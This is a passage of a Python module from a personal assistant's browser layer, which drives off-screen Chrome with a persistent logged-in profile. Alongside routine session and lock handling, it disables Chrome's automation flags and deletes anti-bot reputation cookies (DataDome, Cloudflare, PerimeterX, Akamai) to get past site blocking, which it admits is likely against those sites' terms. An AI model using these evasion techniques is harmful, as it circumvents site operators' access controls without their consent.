"""The browser aish reads with when a fetch is not enough.

`web.read_url` fetches with urllib: fast, cheap, anonymous, and right for most
of the web. It cannot read two kinds of page at all — one rendered entirely by
JavaScript (the fetch returns an empty shell) and one behind a login (the fetch
is a different, logged-out client). This module is the escalation for both: a
REAL Chrome, driven off-screen, with a profile that persists.

**Persistence is the point, not an optimisation.** The profile outlives the
process, so a session the owner established by hand — logging into a portal
once, at a window this module opened for them — is still there next week, and
every later read of that site is made as them. That is why the profile is a
fixed directory rather than a temp dir, and why nothing here ever clears it.

**Where the profile lives is a safety decision.** `~/.local/state/aish/`, NEVER
`~/.config/aish/`: the config tree is auto-committed and pushed to a private
GitHub repo by the knowledge-git agent, and this directory is made of live
session cookies. A profile under config would push the owner's logins to a git
remote on a timer.

**One thread owns the browser, and it runs an event loop.** Playwright binds
its objects to whatever created them, and `read_url` runs on a pool
(`_execute_tool_calls` fans read-only tools out concurrently), so a context
touched from a second thread errors out. Everything is therefore marshalled to
one long-lived owner thread — which also gives single-ownership of the profile
directory for free, since Chrome locks the user-data-dir and a second launch
against a live profile fails.

That thread owns an **asyncio loop** rather than a job queue, and the
difference is the concurrency aish has everywhere else. Read-only tools fan
out because they are network-bound; routed through a serial browser they took
the SUM of their times instead of the slowest (measured live: 7.0s, 11.5s and
14.3s for three pages in one turn — and the third was slow enough that a
half-painted page was mistaken for a block wall). More browsers is not the fix,
because Chrome locks the profile and the profile is the point: one set of the
owner's sessions, shared by every read. So it is one browser with many TABS.
Callers still block; the WORK overlaps.

The context is kept warm between reads (a launch costs ~2s) but closed after
`IDLE_SECONDS`, because this box runs a Home Assistant VM and Colima beside a
16 GB ceiling and an idle Chrome is not free.
"""

from __future__ import annotations

import asyncio
import contextlib
import json
import os
import re
import subprocess
import threading
import time
import urllib.parse
import uuid
from collections.abc import Callable
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

from . import atomic_write, media, paths, vocab
from . import browse as browse_mod
from . import browser_signin as browser_signin
from . import browser_view as browser_view
from . import notify as notify
from . import signin as signin_mod
from .browser_signin import (
    _SCAN_MAX_CHARS as _SCAN_MAX_CHARS,
)
from .browser_signin import (
    _SPOKEN_REQUESTS as _SPOKEN_REQUESTS,
)
from .browser_signin import (
    CAPTCHA_MARKS_JS as CAPTCHA_MARKS_JS,
)
from .browser_signin import (
    CONTRADICTED as CONTRADICTED,
)
from .browser_signin import (
    COULD_NOT_CONFIRM as COULD_NOT_CONFIRM,
)
from .browser_signin import (
    COVERED_SUBMIT as COVERED_SUBMIT,
)
from .browser_signin import (
    DECLARED_WIDGET as DECLARED_WIDGET,
)
from .browser_signin import (
    GESTURE_CLICKED as GESTURE_CLICKED,
)
from .browser_signin import (
    GESTURE_ENTER as GESTURE_ENTER,
)
from .browser_signin import (
    MOVED_ON_NO_SESSION as MOVED_ON_NO_SESSION,
)
from .browser_signin import (
    NEVER_SUBMITTED as NEVER_SUBMITTED,
)
from .browser_signin import (
    PAGE_TEXT_JS as PAGE_TEXT_JS,
)
from .browser_signin import (
    SECOND_FACTOR_JS as SECOND_FACTOR_JS,
)
from .browser_signin import (
    SIGNIN_FORM_JS as SIGNIN_FORM_JS,
)
from .browser_signin import (
    SIGNIN_MASK_JS as SIGNIN_MASK_JS,
)
from .browser_signin import (
    SIGNIN_REJECTION_JS as SIGNIN_REJECTION_JS,
)
from .browser_signin import (
    SIGNIN_STILL_OURS_JS as SIGNIN_STILL_OURS_JS,
)
from .browser_signin import (
    SIGNIN_VIS_JS as SIGNIN_VIS_JS,
)
from .browser_signin import (
    SUBMITTED_UNRECOGNISED as SUBMITTED_UNRECOGNISED,
)
from .browser_signin import (
    UNWATCHED as UNWATCHED,
)
from .browser_signin import (
    VISIBLE_PASSWORDS_JS as VISIBLE_PASSWORDS_JS,
)
from .browser_signin import (
    SignInObserved as SignInObserved,
)
from .browser_signin import (
    SignInResult as SignInResult,
)
from .browser_signin import (
    _announce as _announce,
)
from .browser_signin import (
    _captcha_vendor as _captcha_vendor,
)
from .browser_signin import (
    _carries_the_credential as _carries_the_credential,
)
from .browser_signin import (
    _CredentialWatch as _CredentialWatch,
)
from .browser_signin import (
    _fence_the_origin as _fence_the_origin,
)
from .browser_signin import (
    _hold_credential as _hold_credential,
)
from .browser_signin import (
    _hold_identifier as _hold_identifier,
)
from .browser_signin import (
    _last_attempt_line as _last_attempt_line,
)
from .browser_signin import (
    _press_the_button_again as _press_the_button_again,
)
from .browser_signin import (
    _record_the_outcome as _record_the_outcome,
)
from .browser_signin import (
    _rejection_marks as _rejection_marks,
)
from .browser_signin import (
    _request_carriers as _request_carriers,
)
from .browser_signin import (
    _said_no as _said_no,
)
from .browser_signin import (
    _save_held_credential as _save_held_credential,
)
from .browser_signin import (
    _sign_in_on as _sign_in_on,
)
from .browser_signin import (
    _signin_frame as _signin_frame,
)
from .browser_signin import (
    _signin_lines as _signin_lines,
)
from .browser_signin import (
    _submit_window as _submit_window,
)
from .browser_signin import (
    _the_session_is_up as _the_session_is_up,
)
from .browser_signin import (
    _watch_where_the_credential_goes as _watch_where_the_credential_goes,
)
from .browser_signin import (
    sign_in as sign_in,
)
from .browser_view import (
    _NO_NATIVE_CREDENTIAL_UI as _NO_NATIVE_CREDENTIAL_UI,
)
from .browser_view import (
    TYPED_PASSWORD as TYPED_PASSWORD,
)
from .browser_view import (
    VIEW_CONSOLE_KEPT as VIEW_CONSOLE_KEPT,
)
from .browser_view import (
    VIEW_DESKTOP_WIDTH as VIEW_DESKTOP_WIDTH,
)
from .browser_view import (
    VIEW_DETAIL_MAX_PIXELS as VIEW_DETAIL_MAX_PIXELS,
)
from .browser_view import (
    VIEW_DETAIL_MAX_SCALE as VIEW_DETAIL_MAX_SCALE,
)
from .browser_view import (
    VIEW_DETAIL_QUALITY as VIEW_DETAIL_QUALITY,
)
from .browser_view import (
    VIEW_DRAG_MAX_POINTS as VIEW_DRAG_MAX_POINTS,
)
from .browser_view import (
    VIEW_DRAG_MAX_SECONDS as VIEW_DRAG_MAX_SECONDS,
)
from .browser_view import (
    VIEW_FAILURE_EXCERPT as VIEW_FAILURE_EXCERPT,
)
from .browser_view import (
    VIEW_FAILURE_WAIT_S as VIEW_FAILURE_WAIT_S,
)
from .browser_view import (
    VIEW_FAILURES_KEPT as VIEW_FAILURES_KEPT,
)
from .browser_view import (
    VIEW_HEIGHT as VIEW_HEIGHT,
)
from .browser_view import (
    VIEW_JPEG_QUALITY as VIEW_JPEG_QUALITY,
)
from .browser_view import (
    VIEW_MAX_H as VIEW_MAX_H,
)
from .browser_view import (
    VIEW_MAX_W as VIEW_MAX_W,
)
from .browser_view import (
    VIEW_MIN_H as VIEW_MIN_H,
)
from .browser_view import (
    VIEW_MIN_W as VIEW_MIN_W,
)
from .browser_view import (
    VIEW_SCALE as VIEW_SCALE,
)
from .browser_view import (
    VIEW_SHAPE_MAX as VIEW_SHAPE_MAX,
)
from .browser_view import (
    VIEW_SUPPRESS_PASSKEYS as VIEW_SUPPRESS_PASSKEYS,
)
from .browser_view import (
    VIEW_WIDTH as VIEW_WIDTH,
)
from .browser_view import (
    WITHHELD_CONSOLE as WITHHELD_CONSOLE,
)
from .browser_view import (
    WITHHELD_REPLY as WITHHELD_REPLY,
)
from .browser_view import (
    Detail as Detail,
)
from .browser_view import (
    Frame as Frame,
)
from .browser_view import (
    ViewConsole as ViewConsole,
)
from .browser_view import (
    _count_navigation as _count_navigation,
)
from .browser_view import (
    _count_requests as _count_requests,
)
from .browser_view import (
    _frame as _frame,
)
from .browser_view import (
    _no_native_passkey_ui as _no_native_passkey_ui,
)
from .browser_view import (
    _note_dialog as _note_dialog,
)
from .browser_view import (
    _note_visit as _note_visit,
)
from .browser_view import (
    _open_view as _open_view,
)
from .browser_view import (
    _refuse_upload as _refuse_upload,
)
from .browser_view import (
    _site as _site,
)
from .browser_view import (
    _watch_failures as _watch_failures,
)
from .browser_view import (
    detail_request as detail_request,
)
from .browser_view import (
    drag_steps as drag_steps,
)
from .browser_view import (
    failure_report as failure_report,
)
from .browser_view import (
    header_shape as header_shape,
)
from .browser_view import (
    keep_failures as keep_failures,
)
from .browser_view import (
    request_shape as request_shape,
)
from .browser_view import (
    view_act as view_act,
)
from .browser_view import (
    view_activity as view_activity,
)
from .browser_view import (
    view_detail as view_detail,
)
from .browser_view import (
    view_open as view_open,
)
from .browser_view import (
    view_settled_frame as view_settled_frame,
)
from .browser_view import (
    view_size as view_size,
)
from .paths import state_home

# A launch is ~2s, so the context is kept warm; an idle Chrome is ~400 MB, so
# it does not stay warm for long. See the module docstring on the memory
# ceiling this box actually runs against.
IDLE_SECONDS = 180.0
# The words the model may use for "scroll up" — toward older messages and
# the top of a history. Anything else scrolls down (more results). A small
# closed set, counted like every other word list (docs/vocabularies.md).
_SCROLL_UP = frozenset({"up", "older", "earlier", "top", "history", "back"})

NAV_TIMEOUT_MS = 45_000
# What an ELEMENT gets to become actionable, which is a different question
# from how long a page may take to load. One 45-second click was the whole
# of the act path, and a control that would never become clickable cost the
# lot — six times across two sessions (#244). What 5 seconds cannot do, 45
# will not do either; the escalation in `_press` is what covers the rest.
ACT_TIMEOUT_MS = 5_000
SETTLE_MS = 2_500
LOGIN_WINDOW_TIMEOUT = 15 * 60.0
# An open view suppresses the idle reaper, so it needs its own ceiling: a client
# that vanishes without closing (a phone backgrounding the PWA, a dropped
# socket) would otherwise hold Chrome and the profile lock forever. Generous,
# because a paused 2FA login is the case the reaper must not interrupt.
VIEW_MAX_IDLE = 15 * 60.0
# And an open browse session needs its own, for the same reason (#248). The
# reaper protected a live view and not the model's page, so three minutes of the
# owner READING an answer collected the browser, and his next message — "Provide
# pdf for each" — got "nothing is open to act on". Shorter than the view's
# ceiling because the wait is different: a paused login is a human at a keyboard
# part-way through a task, and this is a human reading a paragraph.
BROWSE_MAX_IDLE = 10 * 60.0

# How many chats may hold a browse tab at once (#272). Every chat gets its own
# page — that is the fix — but a chat costs one tap to start, so the count
# needs a ceiling that is not the number of chats the owner has ever opened.
# Six is judged against the same 16 GB roof as the idle timers: enough that the
# owner driving two or three flows in parallel never notices it, small enough
# that a forgotten tab cannot accumulate into a second Chrome's worth of
# memory. Over the line, the least recently touched page is closed and its chat
# is told `NOTHING_OPEN` — the answer the reaper has always given.
MAX_BROWSE_PAGES = 6

# Off the visible desktop. The window is REAL — that is the whole reason this
# works where headless does not — it simply is not parked where the owner is
# looking. A login window is launched on-screen instead (`_LOGIN_ARGS`).
# The last two are not cosmetic. macOS reports a fully off-screen window as
# OCCLUDED, and Chrome backgrounds an occluded window: rAF throttles to about a
# frame a second or stops. A menu that opens through a JS animation then freezes
# part-way — permanently half-open, permanently off-canvas — which is one of the
# ways a control can be listed and unpressable (#244).
_OFFSCREEN_ARGS = [
    "--window-position=-4000,-4000",
    "--window-size=1440,900",
    "--disable-backgrounding-occluded-windows",
    "--disable-renderer-backgrounding",
]
_LOGIN_ARGS = ["--window-position=80,60", "--window-size=1280,900"]

# Chrome advertises itself as automated by default, and sites that block
# automation outright act on it: measured against allegro.pl, a cold profile's
# FIRST read returned 200 with real prices and every later read on that same
# profile returned 403 — no captcha ever offered, so there was nothing a human
# could have solved. Suppressing these two is what makes repeat reads work.
#
# This is anti-detection, it is likely contrary to those sites' terms, and the
# owner turned it on knowing that (asked and answered, 2026-08-14). It is one
# switch so the decision stays visible and reversible: AISH_BROWSER_STEALTH=0.
_STEALTH_ARGS = ["--disable-blink-features=AutomationControlled"]
_STEALTH_OMIT = ["--enable-automation"]

# Clicked at most once per page, best-effort, failures ignored. An EU consent
# wall is not anti-bot — it is an overlay that buries the page's actual text
# under boilerplate, and on the listing this module was built for it cost about
# a third of the extracted characters. Deliberately a short list of
# unambiguous accept controls: a wrong click here acts as the owner.
#
# **A FLOOR, NEVER THE MECHANISM** (#295 P4, #321). This is a word list, and a
# word list fails by missing: it held `Akceptuj wszystkie` while eon.pl's
# button says *Akceptuję wszystkie cookies*, and `has-text` is a substring
# match — so it missed by the `ę`, the banner stayed over the login button, and
# a site the owner uses weekly quietly stopped working with no signal anywhere.
# What generalises is the structural half — `_COVERED_JS` naming whatever is on
# top of the control, in any language and on any site — and this list is what
# sits UNDER it: still run speculatively when a page opens (cheap, and it keeps
# a banner out of the extracted text), but no longer the only thing that can
# notice one. Its HIT RATE is counted where the structural check has already
# found an obstruction (`browse.CONSENT_TALLY`), so a list that has stopped
# matching is a number on `/browser` rather than silence.
#
# Growing it is deliberately conservative, and dismissing more aggressively is
# NOT the fix here: taking a banner down is a click on a page, and "accept all
# cookies" is a consequence for the owner. Report first; dismiss only where it
# is already dismissing today.
_CONSENT_SELECTORS = vocab.declare(
    "browser._CONSENT_SELECTORS",
    demanded=True,  # counted at `_uncover` only, where the structural check has
    # ALREADY found something covering a control: an ask is a blocked press
    languages="Polish + English, plus vendor-specific ids",
    on_miss=vocab.BREAKS,
    structural="`_COVERED_JS` / `browse.Cover` — the page is asked what sits at "
    "the control's own centre point AND what can be pressed on it, which needs "
    "no words: a miss here now costs one round trip (the model presses the "
    "button aish named) instead of stopping the page dead",
    note="#321 itself: `Akceptuj wszystkie` against the page's `Akceptuje "
    "wszystkie cookies`, missed by one letter, and the sign-in under it failed "
    "for days. Counted at `_uncover` only — where the structural check has "
    "ALREADY found something covering a control.",
    entries=(
    "[data-role='accept-consent']",
    "button#onetrust-accept-btn-handler",
    "button[aria-label='Accept all']",
    "button:has-text('Akceptuj wszystkie')",
    "button:has-text('Zaakceptuj wszystkie')",
    "button:has-text('Accept all')",
))


# A profile Chrome died inside keeps these; every later launch then fails.
_LOCK_FILES = ("SingletonLock", "SingletonSocket", "SingletonCookie")
_LOCK_MARKERS = vocab.declare(
    "browser._LOCK_MARKERS",
    demanded=True,  # `_clear_stale_lock` is reached only after Chrome failed to
    # start: an ask is a launch that is already broken
    languages="English — Chrome's own error text, and Playwright's wrap of it",
    on_miss=vocab.BREAKS,
    note="A miss leaves a dead Chrome's lock in place, so every later launch "
    "fails. Loud at the next launch, not silent.",
    entries=(
        "singletonlock",
        "processsingleton",
        "profile appears to be in use",
        # Playwright's wrap of the same condition, observed verbatim
        # 2026-10-15 (session-20261015-204130, moj.eon.pl): the launch failed
        # with "Opening in existing browser session. This usually means that
        # the profile is already in use by another instance of Chromium." —
        # none of the three entries above matched, so the recovery never ran
        # (1 asked / 0 matched in `aish vocab`, surfaced by the ship warning).
        # In THAT event the holder was alive (Chrome prints this after
        # successfully notifying a live instance), so the right outcome was
        # match-then-refuse, which is what the liveness check gives; what
        # these entries buy is the dead-holder variant of this wording
        # recovering, and the demanded counter no longer crying a standing
        # miss. Their usual cause is a LIVE holder, unlike the three above.
        "profile is already in use",
        "opening in existing browser session",
    ),
)

# What a DEAD PLAYWRIGHT DRIVER looks like in a launch failure. The driver is a
# node process started once per browser thread and cached on `self._playwright`;
# if it is killed (memory pressure on this box has a nearly-full swap) or
# crashes, the cached handle is a corpse and EVERY later launch on it fails the
# same way — so one death wedged the browser for hours until the service was
# restarted (session-20260909-132410: `browse` failed on every URL, google.com
# included, with "Connection closed while reading from the driver"). Matching
# these restarts the driver once instead (`_open`), the same shape as the lock
# recovery beside it.
_DRIVER_DEAD_MARKERS = vocab.declare(
    "browser._DRIVER_DEAD_MARKERS",
    demanded=True,  # consulted only after a launch already failed
    languages="English — Playwright's own driver/transport error text",
    on_miss=vocab.BREAKS,
    note="A miss leaves the dead driver cached, so every later launch fails "
    "until the whole service is restarted. Loud at the next launch.",
    entries=(
        "connection closed",
        "reading from the driver",
        "browser has been closed",
        "target page, context or browser has been closed",
        "target closed",
    ),
)


def _driver_is_dead(exc: BaseException) -> bool:
    """Does this launch failure mean the Playwright driver process is gone?

    Consulted only inside `_open`'s launch except, where a failure already
    happened — so it decides restart-the-driver vs raise, never fires on a
    healthy path."""
    return vocab.hit("browser._DRIVER_DEAD_MARKERS", _DRIVER_DEAD_MARKERS, str(exc).lower())


def lock_holder_alive(lock_target: str) -> bool:
    """Is the Chrome named by a `SingletonLock` (`<host>-<pid>`) still running?

    Errs ALIVE: a target it cannot read, or a PID that answers at all, is a
    live Chrome — the cost of that error is a launch that fails and says so,
    where the opposite error is a second Chrome on the same profile."""
    _, _, pid_text = lock_target.rpartition("-")
    try:
        pid = int(pid_text)
    except ValueError:
        return True
    if pid <= 0:
        return True
    try:
        os.kill(pid, 0)
    except ProcessLookupError:
        return False
    except OSError:
        return True   # exists, owned by someone else
    return True


def _clear_stale_lock(
    exc: BaseException, target_profile: Path | None = None
) -> bool:
    """Remove a dead Chrome's profile lock. True when something was cleared.

    Deliberately narrow: only for errors that NAME a lock, only the lock
    files — never the profile, which is the owner's logins — and **only when
    the Chrome that holds it is dead**. A live holder is the owner's own Chrome
    on this profile (`/browser screen`); clearing its lock and launching would
    put two Chromes on one profile, which is how a profile gets corrupted."""
    if not vocab.hit("browser._LOCK_MARKERS", _LOCK_MARKERS, str(exc).lower()):
        return False
    root = target_profile if target_profile is not None else profile_dir()
    try:
        holder = os.readlink(root / "SingletonLock")
    except OSError:
        holder = ""
    if holder and lock_holder_alive(holder):
        return False
    cleared = False
    for name in _LOCK_FILES:
        path = root / name
        try:
            path.unlink()
            cleared = True
        except OSError:
            continue
    return cleared


# A block page HAS text, which is exactly why "judge it on text" is not enough
# on its own. The original session drowned in these: Jina returned
# "This page maybe requiring CAPTCHA" and the model read it as the page. Letting
# one through here would re-introduce that failure one layer up — the model
# would report a challenge screen's contents as the shop's, and invent from it.
CHALLENGE_MAX_CHARS = 3000
_CHALLENGE_MARKERS = vocab.declare(
    "browser._CHALLENGE_MARKERS",
    languages="Polish + English",
    on_miss=vocab.PERMITS,
    structural="`BLOCK_STATUS` (401/403/405/429/503) and `CHALLENGE_MAX_CHARS` — "
    "the epic's own worked example of a word list that is a floor under a "
    "check needing no words",
    note="A miss hands the model a wall as if it were the page. The status test "
    "beside it catches every wall that answers with one.",
    entries=(
    "verify you are human",
    "are you a human",
    "checking your browser",
    "enable javascript and cookies",
    "captcha",
    "datadome",
    "cf-browser-verification",
    "access to this page has been denied",
    "zweryfikuj, że jesteś człowiekiem",
    "potwierdź, że nie jesteś robotem",
    # The two SEARCH ENGINES word it their own way, and neither says captcha.
    # Measured 2026-08-21 while probing whether the browser could read a
    # results page: bing.com served 105 characters — "One last step. Please
    # solve the challenge below to continue" — with a 200, and `is_challenge`
    # called it CONTENT. Google's /sorry page is the same shape, and it is the
    # one that matters: the day it decides against us, a search fallback would
    # hand the model a wall as if it were the results.
    "solve the challenge",
    "unusual traffic from your computer network",
    "nietypowy ruch z twojej sieci",
))
# The statuses that mean "refused", not "not here" — the ONE authority on that
# question, shared with `web.read_url`, whose escalation to this browser fires
# on exactly this set. It was two lists for a while, and they drifted: this one
# had 401, the fetch side had only 403/429/503, and ticketmaster.pl's event
# pages answer a plain fetch with `401 {"response":"identify"}` — a bot wall
# wearing an auth code. So the fetch failed in 0.2s, the renderer never ran, and
# eight event pages came back as ERROR while the very same browser rendered them
# in full when the owner pasted one in by hand (#257). A status is a wall or it
# is not; there is no version of that fact that differs by which half of the
# read path is asking. 404 and friends stay out on purpose — nothing is there
# to render, and a Chrome launch to prove it costs seconds.
BLOCK_STATUS = (401, 403, 405, 429, 503)


def is_challenge(text: str, status: int | None) -> bool:
    """Does this look like a wall rather than the page?

    Conservative BY LENGTH first: a real listing runs to tens of thousands of
    characters, so anything long is content whatever its status code (the
    measured allegro.pl case is 403 + 23 000 chars of real prices, and must
    stay a success). Only a SHORT body is then judged on its status or its
    wording."""
    body = (text or "").strip()
    if len(body) >= CHALLENGE_MAX_CHARS:
        return False
    lowered = body.lower()
    if vocab.hit("browser._CHALLENGE_MARKERS", _CHALLENGE_MARKERS, lowered):
        return True
    return status in BLOCK_STATUS


# A page that wants a PASSWORD is asking who you are, which means what came back
# is not the account. This is the login-wall twin of `is_challenge`, and it
# exists because a login wall is indistinguishable from a good read by every
# signal `read_url` had: HTTP 200, a full page of text, no error at all. On
# 2026-08-18 the owner approved a card saying his E.ON read would carry his
# session, was handed the logged-out login form, and the model concluded the
# portal was inaccessible and asked him to upload the invoices by hand (#236).
#
# The evidence is the FIELD, never the wording. "Zaloguj się" / "Sign in" sits
# in the navigation of half the logged-in web, so matching words would flag real
# account pages — and would then need maintaining per language, on a corpus
# where the owner's sites are Polish. A password input is the same markup in
# every language, and it appears where a site is actually asking.
_PASSWORD_INPUT = re.compile(r"""<input\b[^>]*\btype\s*=\s*["']?password""", re.I)


def asks_to_sign_in(html: str) -> bool:
    """Does this HTML put a password field in front of the reader?

    The fetch path's version of the question `Page.signin` answers from the live
    DOM. Weaker on purpose, and knowingly: an SPA that builds its form in
    JavaScript serves HTML this cannot see. But a fetch is precisely where a
    server-rendered login wall arrives fully formed in the markup, which is the
    case a plain fetcher meets and the case this has to catch."""
    return bool(_PASSWORD_INPUT.search(html or ""))


# Anti-bot REPUTATION cookies. These are not the site's session and never the
# owner's login — they are the scoring token a bot-management vendor issues,
# and once it has decided against you it keeps deciding against you: measured
# on allegro.pl, a page returning 7 833 characters on a cold profile returned
# ZERO on a warm one, and dropping `datadome` alone took it straight back to
# 7 874. The score is the block, so the score is what gets discarded.
#
# NEVER widen this to "clear the cookies for this host". The same jar holds the
# sessions the owner signed in for by hand, which is the entire reason the
# profile persists; clearing those to fix a scrape would trade the feature for
# the workaround. Deletion is BY NAME, one cookie at a time.
#
# `cf_clearance` is deliberately absent: it is a PASS token, evidence a
# challenge was already solved. Dropping it would throw away a good thing.
_REPUTATION_COOKIES = vocab.declare(
    "browser._REPUTATION_COOKIES",
    demanded=False,  # one ask per jar, whether or not the jar holds one; a jar
    # with nothing to shed sheds nothing, correctly
    languages="vendor cookie names — locale-invariant",
    on_miss=vocab.BREAKS,
    note="A miss leaves the bot-scoring token in place, so a warm profile keeps "
    "reading zero characters where a cold one read thousands. Never widened to "
    "the host's whole jar: that holds the owner's logins.",
    entries=(
    "datadome",        # DataDome — what allegro.pl uses
    "__cf_bm",         # Cloudflare bot management (not cf_clearance)
    "_px", "_pxhd", "_pxvid",   # PerimeterX
    "ak_bmsc", "bm_sz", "bm_sv",  # Akamai Bot Manager
))


async def _shed_reputation(context: Any, url: str) -> bool:
    """Drop this host's bot-scoring cookies. True if anything went.

    Targeted deletion by name — never `clear_cookies()`, which would take the
    owner's logins with it."""
    host = host_of(url)
    if not host:
        return False
    shed = False
    try:
        present = {c.get("name") for c in await context.cookies()}
    except Exception:  # noqa: BLE001 — no jar, nothing to shed
        return False
    for name in _REPUTATION_COOKIES:
        if name not in present:
            continue
        for domain in (host, f".{host}"):
            try:
                await context.clear_cookies(name=name, domain=domain)
                shed = True
            except Exception:  # noqa: BLE001 — best effort, per name
                continue
    # One consultation per jar, not per cookie name, and the jar's size is the
    # candidate count the call site already holds (#322). A vendor that renames
    # its token reads here as a jar full of cookies and nothing shed.
    vocab.note("browser._REPUTATION_COOKIES", matched=shed, candidates=len(present))
    return shed


class BrowserUnavailable(RuntimeError):
    """Playwright or Chrome is not installed — the caller falls back."""


@dataclass
class Page:
    """What a browser read hands back: the RENDERED page, already read.

    Text is taken from the live DOM rather than from serialized HTML, and that
    is not a shortcut — it is the only thing that works. `page.content()`
    serializes the light DOM only, so a site that renders into shadow DOM
    hands back a document with none of its content in it: measured on an
    allegro.pl listing, 362 KB of HTML containing the word "zł" exactly zero
    times, while the rendered text held 23 000 characters and every price. The
    HTML parser cannot recover what the serialization left out, so the browser
    reads what a person would see and hands over that.

    `status` is diagnostic ONLY. A site that dislikes automation may answer 403
    and still serve the whole listing (measured on the same page). Callers
    judge a read by whether it produced TEXT, never by the code.

    `links` is (first line of the anchor's text, absolute href) in DOM order.
    Text alone is not the page on a SHOP: a listing's whole point is which
    offer and at what URL, and rendering it to plain text threw the URL away —
    see `_LINKS_JS`.

    `declared` is the page's own schema.org JSON-LD, raw. It is the half of the
    page written for indexers rather than for people, so `inner_text` cannot
    see it — and it is the only statement of what a page is ABOUT that does not
    have to be inferred from where things sit on it."""

    text: str
    title: str
    images: list[str]
    url: str
    status: int | None
    links: list[tuple[str, str]] = field(default_factory=list)
    declared: list[str] = field(default_factory=list)
    # The page asked for a password. Read off the DOM rather than guessed at
    # from the text, and the caller's only way to tell a signed-in read that
    # WORKED from one whose session has lapsed — the two are identical
    # otherwise, right down to the status code.
    signin: bool = False
    # Files this read produced, as local paths. A URL whose response is a
    # DOCUMENT rather than a page renders as nothing at all, and aish used to
    # conclude "the browser rendered an empty page", refetch anonymously, and
    # tell the owner it could not get his invoices — while holding all seven of
    # them (#246). A navigation that becomes a download is a read that
    # succeeded, with the answer in a file.
    downloads: list[str] = field(default_factory=list)


_OWNER: threading.Thread | None = None
_OWNER_LOCK = threading.Lock()


def state_dir() -> Path:
    return state_home()


def frames_dir() -> Path:
    """Where an evidence frame's bytes land (#289) — its OWN store (#318).

    A store of its own, outside every workspace root, and that location is a
    security property rather than housekeeping. Frames used to go into the
    media store, which is inside `Agent.workspace_roots`, and that boundary's
    whole justification is that reading back what the process already wrote
    UNPROMPTED grants nothing new. Everything else in that store is a picture
    the model asked for; a frame is a picture of a page from outside, written
    unprompted. So `show_image(source=<a frame>)` read the file back through
    `_read_local_image`, `media.store` re-adopted it, and the bytes rode the
    result envelope into the conversation as native image content —
    bannerless, unattributed, and untainted, since a local path carries no
    host for `_brings_outside_content` to see. The store also outlives the
    task, so a page driven in one chat was reachable from the next.

    Moving the bytes out is the whole fix, and it is the same shape #317 used
    for the tool-output cache: the boundary does not grow an exception and the
    file layer does not learn a second provenance path. What a frame needs
    from a store — raw bytes, content addressing, a bounded LRU — is
    `media.py`'s mechanics, which this keeps; what it must not inherit is the
    media store's ADDRESS. (The evidence store next door still cannot hold it:
    that one is text-only by construction, addressed by the sha256 of UTF-8
    and read with `read_text`.)

    Being outside the roots means the web UI cannot serve a frame through
    `/file`, so it has an authorised route of its own (`WebServer.handle_frame`
    → `/frame`). A frame is a RECORD and a record the owner cannot see is not
    one; what changed here is what the MODEL may read, never what he may.

    Resolved here rather than taken from the Agent because the capture happens
    on the browser's own thread, several layers below any agent. Both sides
    read `AISH_STATE_DIR`, and `aish-web` exports it at startup precisely so
    every module that resolves it itself resolves it the same — which is why
    `Agent._is_evidence_frame` asks THIS function rather than deriving a
    second answer from its own state dir.

    Its caps are its own too (`media.FRAME_MAX_*`), which settles the question
    the shared store left open: a frame can no longer evict a picture from one
    of the owner's chats. `docs/browser.md`.
    """
    return state_dir() / "frames"


def downloads_dir() -> Path:
    """Where a file the model downloaded lands.

    Beside the profile, under the state dir, and NOT in the config tree for the
    same reason the profile is not: that tree is auto-committed and pushed. It is
    listed in `Agent.workspace_roots` so `read_pdf` can open what `browse_act`
    just named — otherwise the tool tells the model to read a file the model is
    not allowed to read, which is the #220 asymmetry all over again."""
    return state_dir() / "browser" / "downloads"


def profile_dir() -> Path:
    return state_dir() / "browser" / "profile"


def search_profile_dir() -> Path:
    """Where the SEARCH browser lives — beside the owner's profile, never it.

    A separate directory is the whole mechanism behind reading a results page
    with no gate and no card. `_login_gate` asks one question — does this read
    carry the owner's session? — and a profile that has never signed into
    anything answers it `no` by construction, which is a stronger answer than
    any allowlist could give: an exemption is a claim about a URL, checked
    before navigation and false the moment Google 302s to `accounts.google.com`,
    whereas an empty cookie jar stays empty down every redirect.

    It is ONE extra profile and it stays one. Chrome is not free on a box also
    running a Home Assistant VM and Colima under 16 GB, and "a profile per
    situation" is the fingerprint-rotation arms race `docs/browser.md` already
    refuses. Two identities, each with a reason to exist: the owner's, and
    nobody's."""
    return state_dir() / "browser" / "search-profile"


def seen_file() -> Path:
    """Where the observed-sign-in hint lives. A new NAME on purpose: the file
    it replaces held assertions, this one holds observations, and reusing the
    name would have let the old meaning survive the change."""
    return state_dir() / "browser" / "signed-in-seen.txt"


def search_logins_file() -> Path:
    """What the SEARCH profile is signed into — a separate file, deliberately.

    `logins.txt` is not a note, it is what `is_logged_in` answers from and
    therefore what makes `_login_gate` fire on a `read_url`. The search profile
    is never used by `read_url`, so a sign-in there must not be able to change
    what the owner's reads do — and equally, his sign-ins must not make the
    search browser look signed in when it is not. Two profiles, two records,
    and this one is READ FOR DISPLAY ONLY: nothing gates on it."""
    return state_dir() / "browser" / "search-logins.txt"


# Where the view has BEEN, so reopening something is one tap rather than
# retyping an address. Server-side, in the state dir, deliberately: this is a
# fact about the BROWSER — one Chrome, on one Mac — not about the screen it is
# being driven from, so it must read the same from his phone and his laptop.
# The localStorage version it replaces was per-device by accident.
RECENT_MAX = 20


def recent_file() -> Path:
    return state_dir() / "browser" / "recent.json"


def recent_pages() -> list[dict]:
    try:
        loaded = json.loads(recent_file().read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return []
    return [row for row in loaded if isinstance(row, dict) and row.get("url")][:RECENT_MAX]


def remember_page(url: str, title: str, *, cold: bool = False) -> None:
    """Record a page the view landed on. Never raises — this is bookkeeping
    alongside a screenshot, and a broken file must not cost the frame.

    ONE ENTRY PER HOST, newest first, which is the owner's own framing: ten
    Google pages in a row are ten rows of the same site and push everything
    else off a list whose whole job is breadth. What he wants back is the
    places he has been, not the steps he took through them."""
    host = host_of(url)
    if not host or not url.startswith(("http://", "https://")):
        return
    row = {
        "url": url,
        "title": " ".join((title or "").split())[:120],
        "host": host,
        "profile": "search" if cold else "",
    }
    kept = [r for r in recent_pages() if r.get("host") != host]
    try:
        atomic_write.publish(
            recent_file(),
            json.dumps([row] + kept[: RECENT_MAX - 1], ensure_ascii=False),
            encoding="utf-8",
            private=True,
        )
    except OSError:
        pass


def forget_page(host: str) -> list[dict]:
    kept = [r for r in recent_pages() if r.get("host") != host_of("https://" + host)]
    try:
        atomic_write.publish(
            recent_file(), json.dumps(kept, ensure_ascii=False),
